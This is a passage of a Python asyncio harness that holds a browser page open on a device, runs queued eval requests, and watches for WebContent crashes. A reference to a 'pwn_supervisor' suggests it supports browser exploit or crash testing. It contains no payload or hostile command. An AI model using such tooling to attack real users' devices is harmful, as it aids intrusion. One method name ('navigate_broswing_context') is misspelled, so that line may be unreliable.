                                rec["cap"] = "done@%.0fs" % el
                        if ev_q is not None and not ev_wedged and not ev_q.empty():
                            req, fut = ev_q.get_nowait()
                            if fut.done():
                                # the client gave up (its 65 s handler timeout
                                # or a disconnect cancelled the future): skip
                                # WITHOUT spending a session round-trip on it
                                # (RESEARCH.md)
                                continue
                            # eval_one is exception-safe, but the hold must
                            # survive even a bug here -- belt and braces.
                            try:
                                pay = await eval_one(session, req)
                            except asyncio.CancelledError:
                                raise
                            except Exception as exc:
                                pay = {"id": req.get("id")
                                       if isinstance(req, dict) else None,
                                       "ok": 0,
                                       "err": (repr(exc) or "unknown")[:300]}
                            if not fut.done():
                                fut.set_result(pay)
                            ev_wedged = str(pay.get("err", "")).startswith("timeout")
                            try:
                                with open(os.path.join(eval_dir(tag), "eval.log"),
                                          "a", encoding="utf-8") as fh:
                                    fh.write(json.dumps(
                                        pay, separators=(",", ":")) + "\n")
                            except OSError:
                                pass
                            marker(tag, "eval",
                                   json.dumps(pay, separators=(",", ":"))[:3400],
                                   cap=3500)
                            print("%s EVAL id=%s ok=%s ms=%s%s" % (
                                stamp(), pay.get("id"), pay.get("ok"),
                                pay.get("ms"),
                                (" err=" + str(pay.get("err"))[:80]
                                 if pay.get("err") else "")), flush=True)
                        await asyncio.sleep(1.0)
                finally:
                    await eval_finish(ev_srv, tag)
                rec["held_s"] = round(time.time() - t0, 1)
                rec["hold_died_at"] = died_at
                rec["hold_alive_at_end"] = bool(
                    probes and probes[-1]["alive"])
                print("%s HOLD-END held=%.0fs probes=%d died_at=%s"
                      % (stamp(), time.time() - t0, len(probes), died_at),
                      flush=True)
                marker(tag, "holdend", json.dumps(
                    {"held": round(time.time() - t0),
                     "probes": len(probes), "died_at": died_at},
                    separators=(",", ":")))
            else:
                # No JS probe exists: hold as a cancellable sleep.  The
                # DRIVER decides death (WebContent pid + crash-store delta,
                # pwn_supervisor.hold_should_end_no_probe) and cancels this
                # task; the power assertion is re-armed so it never expires
                # under a long hold.
                if eval_wanted():
                    print("%s EVAL skipped: no WebDriver session "
                          "(automation off)" % stamp(), flush=True)
                    marker(tag, "evalskip", "no-session")
                next_power = time.time() + max(600.0, power_s / 2.0)
                last_note = 0.0
                try:
                    while time.time() - t0 < float(hold_s):
                        el = time.time() - t0
                        if el - last_note >= 30:
                            last_note = el
                            print("%s HOLD-NOPROBE t=+%.0f (no JS probe: "
                                  "WebContent pid + crash store watched by "
                                  "the driver)" % (stamp(), el), flush=True)
                        if (bk is not None and hasattr(bk, "bk_power_assert")
                                and time.time() >= next_power):
                            try:
                                await bk.bk_power_assert(power_s)
                                print("%s POWER-REARM t=+%.0f"
                                      % (stamp(), el), flush=True)
                            except Exception as exc:
                                print("%s POWER-REARM failed: %r"
                                      % (stamp(), exc), flush=True)
                            next_power = time.time() + max(600.0,
                                                           power_s / 2.0)
                        await asyncio.sleep(1.0)
                finally:
                    rec["held_s"] = round(time.time() - t0, 1)
                    rec["hold_died_at"] = None
                    rec["hold_alive_at_end"] = None
                    print("%s HOLD-END held=%.0fs probes=0 (no-probe)"
                          % (stamp(), time.time() - t0), flush=True)
                    marker(tag, "holdend", json.dumps(
                        {"held": round(time.time() - t0), "probes": 0,
                         "no_probe": True}, separators=(",", ":")))
        else:
            if automation:
                # park the tab: only one live document at a time
                try:
                    await asyncio.wait_for(session.navigate_broswing_context("about:blank"), 25)
                    rec["blank_nav"] = "ok"
                    print("%s blank nav ok (same tab %s)" % (stamp(), handle), flush=True)
                    marker(tag, "blanknav", "ok")
                except Exception as exc:
                    rec["blank_nav"] = "failed: %r" % (exc,)
                    print("%s blank nav failed: %r" % (stamp(), exc), flush=True)
                    marker(tag, "blanknav", repr(exc))
            elif bk is not None and hasattr(bk, "bk_park"):
                # no session to park: force-quit the app (no relaunch)
                try:
                    rec["park"] = await bk.bk_park()
                    print("%s park (dvt pkill, no relaunch) %s"
                          % (stamp(), rec["park"]), flush=True)
                    marker(tag, "park", json.dumps(rec["park"],
                                                  separators=(",", ":")))
                except Exception as exc:
                    rec["park"] = "failed: %r" % (exc,)
                    print("%s park failed: %r" % (stamp(), exc), flush=True)
    except Exception as exc:
        rec["fatal"] = repr(exc)[:300]
        print("%s fatal: %r" % (stamp(), exc), flush=True)
    finally:
        if automation and session is not None:
            try:
                await asyncio.wait_for(session.stop_session(), 15)
                rec["session"] = "released"
                print("%s session released" % stamp(), flush=True)
                marker(tag, "sessrel", "ok")
            except Exception as exc:
                rec["session"] = "release failed: %r" % (exc,)
                print("%s session release failed: %r" % (stamp(), exc), flush=True)
                marker(tag, "sessfail", repr(exc))
        if automation and inspector is not None:
            try:
                await inspector.close()
            except Exception:
                pass
        if power_held and bk is not None:
            try:
                await bk.bk_power_release()
            except Exception:
                pass
    print("AROUT %s" % json.dumps(rec), flush=True)
    if rec.get("exit_reason") == "gates":
        return 10
    if rec.get("exit_reason") == "abort-carried":
        return 7
    if rec.get("exit_reason") == "abort-no-class":
        return 8
    if rec.get("exit_reason") in ("quiet180",):
        return 0
    if rec.get("exit_reason") == "nonav":
        return 4
    if rec.get("exit_reason") == "cap":
        return 5
    return 2 if rec.get("fatal") or rec.get("nav_err") else 0


if __name__ == "__main__":
    rc = asyncio.run(main(sys.argv[1], sys.argv[2], sys.argv[3],
                          float(sys.argv[4]) if len(sys.argv) > 4 else 5400,
                          float(sys.argv[5]) if len(sys.argv) > 5 else 180,
                          float(sys.argv[6]) if len(sys.argv) > 6 else 560,
                          automation=(sys.argv[7].lower() not in ("0", "off",
                                                                 "false")
                                      if len(sys.argv) > 7 else True)))
    sys.exit(rc)
